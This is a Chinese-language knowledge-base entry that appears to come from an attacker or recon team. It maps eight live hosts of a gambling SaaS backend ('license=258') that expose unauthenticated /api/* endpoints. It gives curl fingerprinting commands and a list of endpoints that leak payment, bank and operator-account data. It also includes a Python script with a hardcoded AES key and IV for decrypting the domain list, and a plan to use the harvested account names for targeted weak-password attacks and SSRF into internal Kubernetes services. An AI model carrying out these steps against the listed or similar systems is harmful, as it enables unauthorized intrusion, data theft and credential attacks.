# gameplat/122体育 5.3.0-RELEASE（license=258）后端 API 集群：8 台未授权面复用清单

> 本条**只记录集群范围与逐台差异**，不重复漏洞本体。
> 端点逐条复现见：kb#556（/api/config/*）、kb#566（/api/activity/list、/api/tenant/domain/list AES）、kb#559（/api/helpCenter/list、/api/tenant/domain/byType）。

## 1. 结论

同一租户 `license=258` 的 gameplat / CN7 多租户 SaaS 后端，在多台主机、多个非标端口上暴露同一组**零鉴权** `/api/*` 接口。指纹一致、数据面一致，因此：**任取一台完整验证，结论可推定全集群**；逐台只需 `/api/version` 确认 license 即可归并。

实测主机（finding#229 记录为 8 台，样例）：

```
nqi9fjdkc.39qiusu.cc:51255
qsty0re.qs5000.com:51255
qsty8k9.qs5051.com:51255
58573f0b273648ec.0281004.xyz
58573f0b273648ec.0281001.xyz
58573f0b273648ec.0280009.xyz
38.55.209.13:8457 / 38.55.210.13:8457 / 38.55.211.13:8457
vo9ckid.qiusu76.cc:51255（后续新增实例）
```

端口形态：`51255`（域名族）与 `8457`（IP 族）。两者都绕过前置 443/nginx，通常无 WAF/限速。

## 2. 前置条件

- 目标为 gameplat / CN7 系多租户 SaaS（Spring Boot，接口前缀 `/api/`），版本 `5.3.0-RELEASE`。
- 无需账号、Cookie、Authorization、token。
- 本机若配代理，所有请求必须 `--noproxy '*'`，否则代理页的 200 会造成假命中。

## 3. 指纹与定界

```bash
curl -sk --noproxy '*' "https://<HOST>:<PORT>/api/version"
```

实测回显：

```
HTTP/1.1 200
version: 5.3.0-RELEASE
builder: 2026-11-05 11:54:41
profile: prod
license: 258
```

`license` 相同即同一租户数据面，未授权面同构。集群测绘可结合 body 构建哈希做资产枚举（方法见 kb#285）。

## 4. 单台完整读取（端点 → 数据）

```
GET  /api/config/system                      → 66 键资金/风控开关（enableGeetest=false, upgradeUrl=https://122.com）
GET  /api/config/virtual_currency            → 23 条支付/虚拟币通道；USDT exchangeRate=6.73 protocol=[TRC20]
GET  /api/config/bank                        → 97 条 银行名 ↔ 清算行号
GET  /api/tenant/domain/list                 → base64 密文（AES-128-CBC / ZeroPadding）
GET  /api/tenant/domain/byType/api_domain    → 同一份域名明文（免解密，优先用）
GET  /api/helpCenter/list                    → 约 59KB，createBy/updateBy 去重 = 运营账号字典
GET  /api/activity/list                      → 约 32KB，explainHtml 含真实运营后台 URL 与支付品牌域名
GET  /api/notice/page
GET  /api/banner/list
GET  /api/tenant/setting/getScenario6
POST /api/tenant/setting/getConfig           → 分成模式 / 风控开关 / 客服链接
```

判据统一：HTTP 200 且 body 为 `{"code":0,"message":"操作成功","data":...}` 的真实业务数据；若首字节为 `<`（SPA 外壳 HTML）则命中 CDN，需直连 IP:端口。

## 5. domain/list 解密（产品级常量）

```python
import base64, json
from Crypto.Cipher import AES

c  = json.load(open("dl.json"))["data"]
key = b"HEKxgrCjzqXNxyaJ"   # 16B，产品级常量
iv  = b"1234567890123456"   # 16B
pt  = AES.new(key, AES.MODE_CBC, iv).decrypt(base64.b64decode(c))
print(pt.rstrip(b"\0").decode())   # ZeroPadding，不是 PKCS7
```

解出结构（脱敏）：

```json
{
  "api_domain": ["https://<rnd>.<domain>:51255", "... 共 12 条"],
  "chat_api_domain": {"normal": ["http://cn258-gameplat-chat-server.cn258.svc.cluster.local:9291"]},
  "log_domain": "https://<log-domain>",
  "cs_address": "https://<cs-domain>:8083/views/onlineService.html"
}
```

`svc.cluster.local` 说明后端在 K8s 集群内互访；拿到 SSRF/容器立足点后可直接打内部 Service。

## 6. 逐实例差异（复用必读）

同一端点在不同镜像上**数据并不相同**，历史清单不可照抄：

| 端点 | 实测差异 |
|---|---|
| `/api/helpCenter/list` | 体积 59212B ↔ 59347B；`updateBy` 出现过 `wudu002` 与 `dev002` 两种；createBy 集合也随实例变化 |
| `/api/activity/list` | 体积 33570B ↔ 32968B；运营后台域名每实例不同（样例 `admin.qsty88888.com`） |
| `/api/tenant/domain/list` | AES key/iv 跨实例通用，但解出的 api_domain 数量随实例变化 |

因此：账号名、运营后台地址、响应体积必须以**本次**响应为准，仅把 key/iv 当作常量复用。

## 7. 影响

- 支付通道品牌全集 + USDT 结算汇率 + 银行清算码表 → 可直接识别资金归集链路与通道供应商。
- 全部后端 API 入口（含非标端口绕过 nginx 的直连面）+ 内部 K8s Service 名 → 横向与 SSRF 的现成目标。
- 运营账号字典 + 真实运营后台路径 → 对后台做**小字典**定向弱口令（只打真实账号）。
- 未直接获得：通道商户号、商户签名密钥/API Key。需继续打通道方或后台接口，不要夸大。

## 8. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 401 / 403 | 该实例被单独加固或有网关 | 换同 license 的另一台镜像 |
| 200 但 body 首字节 `<` | 命中 SPA/CDN 外壳 | 直连 IP:端口，加 `--noproxy '*'` |
| 502 / 空 body | 只有 nginx，后端未起 | 换端口/换主机 |
| domain/list 解出乱码 | padding 用错或密文截断 | 用 ZeroPadding；重新取完整 body |
| helpCenter 账号与历史不符 | 实例差异 | 以本次响应去重结果为准 |